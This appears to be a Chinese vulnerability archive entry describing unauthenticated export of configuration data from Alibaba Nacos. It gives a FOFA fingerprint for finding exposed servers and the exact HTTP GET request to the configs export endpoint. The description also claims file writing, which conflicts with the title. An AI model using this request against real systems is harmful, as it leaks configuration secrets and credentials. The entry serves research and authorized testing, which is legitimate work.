---
title: Nacos未授权下载配置信息
cve: ''
severity: 高危
type: 信息泄漏
vendor: alibaba
product: Nacos
published: '2024-06-05'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7227.html
biupoc_url: https://poc.biu.life/ti/pODC4Xviov0Mk7FyYkGSbdsR5Zb3n7STYD8qj82iFJQ56RL9x1LProOeEjQJGLwKf9q7u-Cqo55X9ho
references:
- https://www.ddpoc.com/DVB-2024-7227.html
---

# Nacos未授权下载配置信息

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pODC4Xviov0Mk7FyYkGSbdsR5Zb3n7STYD8qj82iFJQ56RL9x1LProOeEjQJGLwKf9q7u-Cqo55X9ho) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：信息泄漏
- **影响产品**：Nacos
- **收录日期**：2024-06-05
- **PoC 状态**：Public

## 描述

Nacos是阿里开放的一款中间件，它主要提供三种功能：持久化节点注册，非持久化节点注册和配置管理。系统存在未鉴权的接口，攻击者可直接写入文件

## PoC

```http
# Nacos未授权下载配置信息



Nacos未授权下载配置信息



## fofa



```javascript

icon_hash="13942501"

```



## poc



```java

GET /v1/cs/configs?export=true&group=&tenant=&appName=&ids=&dataId= HTTP/1.1

Host: 

```



![图片](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202409191401675.png)
```

独立文件：[`pocs/2024/2024_nacos未授权下载配置信息.http`](../../pocs/2024/2024_nacos未授权下载配置信息.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7227.html
